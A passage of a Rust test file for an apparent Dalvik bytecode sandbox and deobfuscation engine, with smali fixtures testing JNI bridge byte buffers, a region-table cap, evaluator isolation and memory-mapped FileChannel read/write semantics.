    const/4 v1, 0x5
    invoke-virtual {v0, v1}, Ljava/nio/ByteBuffer;->get(I)B
    move-result v1
    aput-byte v1, v2, v3
    return-object v2
.end method
"#;
    with_smali(&[("W2.smali", smali)], |p| {
        let lift = lift_fn(p);
        let bridge = Wave2Bridge;
        let mut sess =
            SandboxSession::new(p, &lift, None, None, SandboxPolicy::default())
                .with_jni_bridge(&bridge);
        let m_run = find_method(p, "Ltest/W2;", "run", "()[B");
        let rep = sess.call(&base_req(m_run, vec![]));
        assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
        assert_eq!(
            rep.response.value,
            Some(WireValue::Array(WireArray::Byte(vec![
                0xaa_u8 as i8,
                0xbb_u8 as i8,
                0x11,
                0x7f,
                0,
                0,
            ])))
        );

        // MAX_BRIDGE_REGIONS cap enforced deterministically.
        let mut rt = dexrs_vm::region::RegionTable::new();
        for i in 0..dexrs_vm::region::MAX_BRIDGE_REGIONS {
            rt.bind_vm_array(
                dexrs_vm::ObjId(10_000 + i as u32),
                16,
                false,
                dexrs_vm::region::RegionBacking::DirectBytes,
            )
            .expect("within cap");
        }
        assert!(rt
            .bind_vm_array(
                dexrs_vm::ObjId(20_000),
                16,
                false,
                dexrs_vm::region::RegionBacking::DirectBytes,
            )
            .is_err());

        // PureFold stays completely isolated from RegionTable.
        let facts = EvalFacts::default();
        let opts = DeobfOptions::default();
        let mut ev = Evaluator::new(EvalCx {
            program: p,
            facts: &facts,
            opts: &opts,
            lift: &lift,
        });
        let pf = ev.call(
            &RootCall {
                site: m_run,
                kind: InvokeKind::Static,
                method: m_run,
                args: vec![],
            },
            &mut Fuel::new(200_000),
        );
        assert!(pf.result.is_err(), "PureFold must refuse native bridge call");
    })
    .expect("smali test ran");
}

#[test]
fn wave3_file_channel_map_read_write_private_force_and_ro_exception() {
    let smali = r#"
.class public Ltest/W3;
.super Ljava/lang/Object;

.method public static run()I
    .registers 9
    new-instance v0, Ljava/io/File;
    const-string v1, "/data/data/com.example.app/mapped.bin"
    invoke-direct {v0, v1}, Ljava/io/File;-><init>(Ljava/lang/String;)V

    new-instance v1, Ljava/io/RandomAccessFile;
    const-string v2, "rw"
    invoke-direct {v1, v0, v2}, Ljava/io/RandomAccessFile;-><init>(Ljava/io/File;Ljava/lang/String;)V
    invoke-virtual {v1}, Ljava/io/RandomAccessFile;->getChannel()Ljava/nio/channels/FileChannel;
    move-result-object v2

    sget-object v3, Ljava/nio/channels/FileChannel$MapMode;->READ_WRITE:Ljava/nio/channels/FileChannel$MapMode;
    const-wide/16 v4, 0x0
    const-wide/16 v6, 0x10
    invoke-virtual/range {v2 .. v7}, Ljava/nio/channels/FileChannel;->map(Ljava/nio/channels/FileChannel$MapMode;JJ)Ljava/nio/MappedByteBuffer;
    move-result-object v3

    invoke-virtual {v3}, Ljava/nio/MappedByteBuffer;->isLoaded()Z
    move-result v4
    if-eqz v4, :fail
    invoke-virtual {v3}, Ljava/nio/MappedByteBuffer;->load()Ljava/nio/MappedByteBuffer;

    const/4 v4, 0x0
    const v5, 0x12345678
    invoke-virtual {v3, v4, v5}, Ljava/nio/ByteBuffer;->putInt(II)Ljava/nio/ByteBuffer;
    invoke-virtual {v3}, Ljava/nio/MappedByteBuffer;->force()Ljava/nio/MappedByteBuffer;

    # PRIVATE mapping writes must not modify the underlying file.
    sget-object v3, Ljava/nio/channels/FileChannel$MapMode;->PRIVATE:Ljava/nio/channels/FileChannel$MapMode;
    const-wide/16 v4, 0x0
    const-wide/16 v6, 0x10
    invoke-virtual/range {v2 .. v7}, Ljava/nio/channels/FileChannel;->map(Ljava/nio/channels/FileChannel$MapMode;JJ)Ljava/nio/MappedByteBuffer;
    move-result-object v3
    const/4 v4, 0x0
    const v5, 0x77777777
    invoke-virtual {v3, v4, v5}, Ljava/nio/ByteBuffer;->putInt(II)Ljava/nio/ByteBuffer;
    invoke-virtual {v3}, Ljava/nio/MappedByteBuffer;->force()Ljava/nio/MappedByteBuffer;

    invoke-virtual {v2}, Ljava/nio/channels/FileChannel;->close()V
    invoke-virtual {v1}, Ljava/io/RandomAccessFile;->close()V

    # FileInputStream sees the READ_WRITE bytes (0x12, 0x34, 0x56, 0x78), not PRIVATE.
    new-instance v1, Ljava/io/FileInputStream;
    invoke-direct {v1, v0}, Ljava/io/FileInputStream;-><init>(Ljava/io/File;)V
    const/4 v2, 0x4
    new-array v2, v2, [B
    invoke-virtual {v1, v2}, Ljava/io/FileInputStream;->read([B)I
    invoke-virtual {v1}, Ljava/io/FileInputStream;->close()V
    const/4 v3, 0x0
    aget-byte v3, v2, v3
    and-int/lit16 v3, v3, 0xff
    shl-int/lit8 v3, v3, 0x18
    const/4 v4, 0x1
    aget-byte v4, v2, v4
    and-int/lit16 v4, v4, 0xff
    shl-int/lit8 v4, v4, 0x10
    or-int/2addr v3, v4
    const/4 v4, 0x2
    aget-byte v4, v2, v4
    and-int/lit16 v4, v4, 0xff
    shl-int/lit8 v4, v4, 0x8
    or-int/2addr v3, v4
    const/4 v4, 0x3
    aget-byte v4, v2, v4
    and-int/lit16 v4, v4, 0xff
    or-int/2addr v3, v4

    # READ_WRITE on read-only channel throws NonWritableChannelException.
    new-instance v1, Ljava/io/RandomAccessFile;
    const-string v2, "r"
    invoke-direct {v1, v0, v2}, Ljava/io/RandomAccessFile;-><init>(Ljava/io/File;Ljava/lang/String;)V
    invoke-virtual {v1}, Ljava/io/RandomAccessFile;->getChannel()Ljava/nio/channels/FileChannel;
    move-result-object v2
    :try_start
    sget-object v3, Ljava/nio/channels/FileChannel$MapMode;->READ_WRITE:Ljava/nio/channels/FileChannel$MapMode;
    const-wide/16 v4, 0x0
    const-wide/16 v6, 0x4
    invoke-virtual/range {v2 .. v7}, Ljava/nio/channels/FileChannel;->map(Ljava/nio/channels/FileChannel$MapMode;JJ)Ljava/nio/MappedByteBuffer;
    :try_end
    .catch Ljava/nio/channels/NonWritableChannelException; {:try_start .. :try_end} :ok_ro
    goto :fail
:ok_ro
    invoke-virtual {v2}, Ljava/nio/channels/FileChannel;->close()V
    invoke-virtual {v1}, Ljava/io/RandomAccessFile;->close()V
    const/4 v0, 0x0
    aget-byte v0, v2, v0
    return v0
:fail
    const/4 v0, -0x1
    return v0
.end method
"#;
    let fixed_smali = smali.replace(
        "    const/4 v0, 0x0\n    aget-byte v0, v2, v0\n    return v0",
        "    return v8",
    ).replace(
        "    const/4 v4, 0x3\n    aget-byte v4, v2, v4\n    and-int/lit16 v4, v4, 0xff\n    or-int/2addr v3, v4",
        "    const/4 v4, 0x3\n    aget-byte v4, v2, v4\n    and-int/lit16 v4, v4, 0xff\n    or-int v8, v3, v4",
    );
    with_smali(&[("W3.smali", &fixed_smali)], |p| {
        let lift = lift_fn(p);
        let mut sess = SandboxSession::new(p, &lift, None, None, SandboxPolicy::default());
        let m_run = find_method(p, "Ltest/W3;", "run", "()I");
        let rep = sess.call(&base_req(m_run, vec![]));
        assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
        assert_eq!(rep.response.value, Some(WireValue::Int(0x1234_5678)));
    })
    .expect("smali test ran");
}
